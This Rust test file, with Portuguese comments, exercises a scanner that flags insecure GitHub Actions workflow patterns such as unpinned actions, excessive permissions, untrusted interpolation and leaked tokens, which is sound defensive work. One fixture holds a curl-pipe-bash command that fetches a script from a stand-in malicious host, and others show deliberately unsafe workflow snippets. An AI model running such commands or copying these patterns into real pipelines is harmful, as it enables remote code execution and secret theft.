// Testes extraidos de scanner.rs (A107: monolito >800 linhas).
use super::*;

fn wf_from(raw: &str) -> WorkflowFile {
    let yaml = serde_norway::from_str::<Value>(raw).ok();
    WorkflowFile {
        rel_path: ".github/workflows/ci.yml".to_string(),
        raw: raw.to_string(),
        yaml,
    }
}

fn has_rule(findings: &[Finding], rule: &str) -> bool {
    findings.iter().any(|f| f.rule_id == rule)
}

const CLEAN: &str = r#"name: CI
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    steps:
      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09
"#;

#[test]
fn workflow_limpo_nao_tem_achados() {
    let wf = wf_from(CLEAN);
    let findings = audit_workflow(&wf);
    assert!(findings.is_empty(), "achados inesperados: {findings:?}");
}

#[test]
fn detecta_action_sem_sha() {
    let wf = wf_from("name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@v5\n");
    let findings = audit_workflow(&wf);
    assert!(has_rule(&findings, "CG-001"));
}

#[test]
fn tag_coberta_pelo_lockfile_nao_e_achado() {
    // Tag + lockfile é pin válido: o runner executa o commit travado.
    // Foi assim que o bug real apareceu — o runner REJEITA `uses:` com
    // SHA quando há lockfile ("invalid lockfile pin"), então o
    // mecanismo certo é tag no YAML + commit no lockfile.
    let lock = ActionsLock::from_yaml(
            "version: 'v0.0.3'\nworkflows:\n    '.github/workflows/ci.yml':\n        - 'actions/checkout@v5'\ndependencies:\n    'actions/checkout@v5':\n        ref: 'v5'\n        commit: 'sha1-fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09'\n        owner_id: 44036562\n        repo_id: 197814629\n",
        );
    assert!(lock.is_locked("actions/checkout@v5"));
    assert_eq!(
        lock.locked_commit("actions/checkout@v5").as_deref(),
        Some("fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09")
    );
    let wf = wf_from("name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@v5\n");
    let findings = audit_workflow_with_lock(&wf, &lock);
    assert!(!has_rule(&findings, "CG-001"));
    // Outra tag, sem cobertura no lockfile, continua sendo achado.
    let wf2 = wf_from("name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/setup-node@v4\n");
    let findings2 = audit_workflow_with_lock(&wf2, &lock);
    assert!(has_rule(&findings2, "CG-001"));
    // Subpath (`github/codeql-action/upload-sarif@v4`) é coberto pela
    // entrada do repositório (`github/codeql-action@v4`): o lockfile
    // só aceita chaves OWNER/REPO@REF e o pin é do repositório+commit.
    let lock2 = ActionsLock::from_yaml(
            "version: 'v0.0.3'\ndependencies:\n    'github/codeql-action@v4':\n        ref: 'v4'\n        commit: 'sha1-915412ff23e8b7659517e607487dbeae018f2934'\n        owner_id: 9919\n        repo_id: 259445878\n",
        );
    assert!(lock2.is_locked("github/codeql-action/upload-sarif@v4"));
    let wf3 = wf_from("name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: github/codeql-action/upload-sarif@v4\n");
    let findings3 = audit_workflow_with_lock(&wf3, &lock2);
    assert!(!has_rule(&findings3, "CG-001"));
    // Lockfile quebrado não prova nada (fail-closed).
    let broken = ActionsLock::from_yaml("isto: [não é um lockfile válido");
    assert!(!broken.is_locked("actions/checkout@v5"));
}

#[test]
fn sha_pinning_valido_nao_e_achado() {
    let wf = wf_from(CLEAN);
    let findings = audit_workflow(&wf);
    assert!(!has_rule(&findings, "CG-001"));
}

#[test]
fn detecta_pull_request_target_e_write_all() {
    let raw = "name: CI\non: pull_request_target\npermissions: write-all\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(has_rule(&findings, "CG-002"));
    assert!(has_rule(&findings, "CG-003"));
    assert!(!has_rule(&findings, "CG-009"));
}

#[test]
fn detecta_interpolacao_nao_confiavel_e_segredo_no_run() {
    let raw = "name: CI\non: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo \"${{ github.event.issue.title }}\"\n      - run: echo \"${{ secrets.MEU_TOKEN }}\"\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(has_rule(&findings, "CG-004"));
    assert!(has_rule(&findings, "CG-005"));
}

#[test]
fn detecta_url_externa_e_curl_pipe_bash() {
    let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: curl -fsSL https://exemplo-malicioso.test/install.sh | bash\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(has_rule(&findings, "CG-006"));
    assert!(has_rule(&findings, "CG-014"));
}

#[test]
fn url_do_github_nao_e_exfiltracao() {
    let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: curl -fsSL https://raw.githubusercontent.com/org/repo/main/install.sh -o install.sh\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(!has_rule(&findings, "CG-006"));
}

#[test]
fn detecta_job_sem_timeout_e_sem_permissions() {
    let raw = "name: CI\non: [push]\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(has_rule(&findings, "CG-009"));
    assert!(has_rule(&findings, "CG-010"));
}

#[test]
fn detecta_segredo_literal_e_env_global() {
    // O segredo falso é gerado em tempo de teste — nunca commitado.
    let fake = format!("ghp_{}", "a".repeat(36));
    let raw = format!("name: CI\non: [push]\npermissions:\n  contents: read\nenv:\n  TOKEN: ${{{{ secrets.X }}}}\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo {fake}\n");
    let findings = audit_workflow(&wf_from(&raw));
    assert!(has_rule(&findings, "CG-012"));
    assert!(has_rule(&findings, "CG-013"));
}

#[test]
fn yaml_invalido_vira_achado_sem_quebrar() {
    let wf = wf_from("name: [unclosed\n  bad: indent: : :");
    let findings = audit_workflow(&wf);
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].rule_id, "CG-000");
}

#[test]
fn detecta_action_comprometida_sem_sha() {
    let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: tj-actions/changed-files@v46\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(has_rule(&findings, "CG-001"));
    assert!(has_rule(&findings, "CG-007"));
}

#[test]
fn action_comprometida_coberta_pelo_lockfile_nao_e_achado() {
    // Commit travado no lockfile = código determinístico; o risco do
    // CG-007 ("sem garantia de qual código vai rodar") não se aplica.
    let lock = ActionsLock::from_yaml(
            "version: 'v0.0.3'\ndependencies:\n    'tj-actions/changed-files@v46':\n        ref: 'v46'\n        commit: 'sha1-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'\n        owner_id: 1\n        repo_id: 2\n",
        );
    let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: tj-actions/changed-files@v46\n";
    let findings = audit_workflow_with_lock(&wf_from(raw), &lock);
    assert!(!has_rule(&findings, "CG-001"));
    assert!(!has_rule(&findings, "CG-007"));
}

#[test]
fn detecta_token_entregue_a_action_de_terceiros() {
    let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: some-org/some-action@v1\n        with:\n          token: ${{ secrets.GITHUB_TOKEN }}\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(has_rule(&findings, "CG-011"));
}

#[test]
fn detecta_token_entregue_via_env_a_action_de_terceiros() {
    // `env:` também entrega o token à action — o `with:` não é a
    // única porta. Um passo `run:` com o mesmo `env:` NÃO conta:
    // ali o token fica com o shell do próprio repositório.
    let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: some-org/some-action@v1\n        env:\n          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(has_rule(&findings, "CG-011"));
    // O mesmo env num passo `run:` (sem `uses:`) não dispara.
    let raw2 = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: gh api user/repos\n        env:\n          GH_TOKEN: ${{ github.token }}\n";
    let findings2 = audit_workflow(&wf_from(raw2));
    assert!(!has_rule(&findings2, "CG-011"));
}
// ---- Auditoria 12/12, passadas 3/4 (gaps 4.3–4.5) ----

#[test]
fn contextos_maiusculos_nao_escapam() {
    let raw = "name: CI\non: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo \"${{ GITHUB.EVENT.ISSUE.TITLE }}\"\n      - run: echo \"${{ SECRETS.MEU_TOKEN }}\"\n";
    let findings = audit_workflow(&wf_from(raw));
    assert!(has_rule(&findings, "CG-004"), "{findings:?}");
    assert!(has_rule(&findings, "CG-005"), "{findings:?}");
}

#[test]
fn segredo_em_comentario_e_ao_lado_de_referencia_e_achado() {
    let fake = format!("ghp_{}", "a".repeat(36));
    let raw = format!(
            "name: CI\non: [push]\npermissions:\n  contents: read\n# token antigo: {fake}\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo ${{{{ secrets.X }}}} {fake}\n"
        );
    let findings = audit_workflow(&wf_from(&raw));
    let cg012 = findings.iter().filter(|f| f.rule_id == "CG-012").count();
    assert_eq!(cg012, 2, "{findings:?}");
    // E o snippet continua mascarado.
    assert!(findings.iter().all(|f| !f.snippet.contains("ghp_")));
}

#[test]
fn docker_sem_digest_e_achado_com_digest_nao() {
    let sem = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: docker://alpine:3.20\n";
    assert!(has_rule(&audit_workflow(&wf_from(sem)), "CG-001"));
    let com = format!(
            "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - uses: docker://alpine@sha256:{}\n",
            "a".repeat(64)
        );
    assert!(!has_rule(&audit_workflow(&wf_from(&com)), "CG-001"));
}

#[test]
fn permissoes_de_job_em_mapa_excessivas_sao_achado() {
    // 3+ escopos de escrita num job = excesso (CG-003).
    let raw = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    permissions:\n      contents: write\n      pull-requests: write\n      issues: write\n    steps:\n      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09\n";
    assert!(has_rule(&audit_workflow(&wf_from(raw)), "CG-003"));
    // Write pontual no job é menor privilégio — não é achado.
    let ok = "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    permissions:\n      contents: read\n      security-events: write\n    steps:\n      - uses: actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09\n";
    assert!(!has_rule(&audit_workflow(&wf_from(ok)), "CG-003"));
}

#[test]
fn snippet_tem_teto_de_tamanho() {
    let longa = "x".repeat(5000);
    let raw = format!(
            "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo \"${{{{ github.event.issue.title }}}} {longa}\"\n"
        );
    let findings = audit_workflow(&wf_from(&raw));
    assert!(findings.iter().all(|f| f.snippet.chars().count() <= 301));
}

#[test]
fn actions_lock_gigante_e_ignorado_sem_travar() {
    // Gap 4.3: lockfile acima do teto = vazio (fail-closed), sem ler tudo.
    let dir = tempfile::TempDir::new().unwrap();
    let wf_dir = dir.path().join(".github").join("workflows");
    std::fs::create_dir_all(&wf_dir).unwrap();
    std::fs::write(
        wf_dir.join("actions.lock"),
        "x".repeat((MAX_WORKFLOW_BYTES + 1) as usize),
    )
    .unwrap();
    let lock = ActionsLock::load(dir.path());
    assert!(lock.pins.is_empty());
    // read_capped_string recusa diretório (não-arquivo regular).
    assert!(read_capped_string(&wf_dir, MAX_WORKFLOW_BYTES).is_err());
}
